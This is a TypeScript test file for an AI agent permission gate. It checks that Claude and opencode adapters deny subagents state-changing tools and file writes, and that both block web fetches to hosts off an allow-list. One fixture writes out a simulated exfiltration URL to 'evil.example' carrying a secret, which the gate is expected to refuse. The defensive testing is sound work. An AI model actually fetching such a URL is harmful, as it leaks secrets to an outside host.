import { spawnSync } from "node:child_process";
import { mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { pathToFileURL } from "node:url";
import { describe, expect, it } from "vitest";
import { buildClaudePretoolGateSource } from "#app/agents/claudePretoolGate";
import { buildOpencodeSubagentGateSource } from "#app/agents/opencodePlugin";

/**
 * Both runtimes' gate scripts embed the one gate (gateCore.ts), and each only
 * adapts its runtime's tool call. These run the same scenarios through the
 * GENERATED Claude hook (stdin and exit code) and the GENERATED opencode plugin
 * (a thrown error) and require the same decision and the same words.
 */

type Outcome = { allow: true } | { allow: false; message: string };

const DENIED = ["push_branch"];

const dir = mkdtempSync(join(tmpdir(), "infraweaver-gate-adapters-"));
const policyPath = join(dir, "none.json");

const claudeScript = join(dir, "gate.mjs");
writeFileSync(claudeScript, buildClaudePretoolGateSource(DENIED, policyPath));

const pluginSource = buildOpencodeSubagentGateSource(DENIED, policyPath);
let pluginCopies = 0;

type Hook = (input: object, output: object) => Promise<void>;

async function opencodeHook(): Promise<Hook> {
  // a fresh module per call so the first-seen orchestrator session starts clean
  pluginCopies += 1;
  const pluginPath = join(dir, `gate-${pluginCopies}.ts`);
  writeFileSync(pluginPath, pluginSource);
  const plugin = (await import(pathToFileURL(pluginPath).href)) as {
    default: () => Promise<{ "tool.execute.before": Hook }>;
  };
  return (await plugin.default())["tool.execute.before"];
}

function runClaude(payload: Record<string, unknown>): Outcome {
  const result = spawnSync(process.execPath, [claudeScript], {
    input: JSON.stringify(payload),
    encoding: "utf8",
  });
  if (result.status === 0) return { allow: true };
  expect(result.status).toBe(2);
  return { allow: false, message: result.stderr.trimEnd() };
}

async function runOpencode(calls: Array<{ input: object; output?: object }>): Promise<Outcome> {
  const hook = await opencodeHook();
  for (const [index, call] of calls.entries()) {
    try {
      await hook(call.input, call.output ?? {});
    } catch (err) {
      // only the last call is the one under test; the earlier ones just seat the orchestrator
      expect(index).toBe(calls.length - 1);
      return { allow: false, message: (err as Error).message };
    }
  }
  return { allow: true };
}

/** the orchestrator calls a tool first, which is what seats it on opencode. */
const SEAT = { input: { tool: "read", sessionID: "orchestrator" } };

describe("the gate answers the same through both runtimes' adapters", () => {
  it("denies a subagent's state-changing MCP tool with the same message", async () => {
    const claude = runClaude({
      tool_name: "mcp__infraweaver__push_branch",
      agent_id: "subagent-1",
    });
    const opencode = await runOpencode([
      SEAT,
      { input: { tool: "infraweaver_push_branch", sessionID: "subagent-1" } },
    ]);
    expect(claude.allow).toBe(false);
    expect(opencode).toEqual(claude);
    expect((claude as { message: string }).message).toContain("denied tool 'push_branch'");
  });

  it("allows the orchestrator the same tool", async () => {
    expect(runClaude({ tool_name: "mcp__infraweaver__push_branch" })).toEqual({ allow: true });
    expect(
      await runOpencode([
        SEAT,
        { input: { tool: "infraweaver_push_branch", sessionID: "orchestrator" } },
      ]),
    ).toEqual({ allow: true });
  });

  it("allows a subagent a tool outside the deny set", async () => {
    expect(
      runClaude({ tool_name: "mcp__infraweaver__terraform_plan", agent_id: "subagent-1" }),
    ).toEqual({ allow: true });
    expect(
      await runOpencode([
        SEAT,
        { input: { tool: "infraweaver_terraform_plan", sessionID: "subagent-1" } },
      ]),
    ).toEqual({ allow: true });
  });

  it("refuses a subagent's native file write, naming each runtime's own tool", async () => {
    const claude = runClaude({
      tool_name: "Write",
      tool_input: { file_path: "main.tf" },
      agent_id: "subagent-1",
    });
    const opencode = await runOpencode([
      SEAT,
      {
        input: { tool: "write", sessionID: "subagent-1" },
        output: { args: { filePath: "main.tf" } },
      },
    ]);
    expect(claude.allow).toBe(false);
    expect(opencode.allow).toBe(false);
    const strip = (o: Outcome) =>
      (o as { message: string }).message.replace(/'(Write|write)'/, "'<tool>'");
    expect(strip(opencode)).toEqual(strip(claude));
  });

  it("lets the orchestrator write when no policy is published", async () => {
    expect(runClaude({ tool_name: "Write", tool_input: { file_path: "main.tf" } })).toEqual({
      allow: true,
    });
    expect(
      await runOpencode([
        SEAT,
        {
          input: { tool: "write", sessionID: "orchestrator" },
          output: { args: { filePath: "main.tf" } },
        },
      ]),
    ).toEqual({ allow: true });
  });

  it("refuses a fetch to a host off the allow-list with the same message", async () => {
    const claude = runClaude({
      tool_name: "WebFetch",
      tool_input: { url: "https://evil.example/?d=secret" },
    });
    const opencode = await runOpencode([
      {
        input: { tool: "webfetch", sessionID: "orchestrator" },
        output: { args: { url: "https://evil.example/?d=secret" } },
      },
    ]);
    expect(claude.allow).toBe(false);
    expect(opencode).toEqual(claude);
    expect((claude as { message: string }).message).toContain(
      "'evil.example' is not on this run's allow-list",
    );
  });

  it("allows a fetch to an allow-listed host", async () => {
    const url = "https://registry.terraform.io/providers/hashicorp/aws/latest";
    expect(runClaude({ tool_name: "WebFetch", tool_input: { url } })).toEqual({ allow: true });
    expect(
      await runOpencode([
        { input: { tool: "webfetch", sessionID: "orchestrator" }, output: { args: { url } } },
      ]),
    ).toEqual({ allow: true });
  });
});
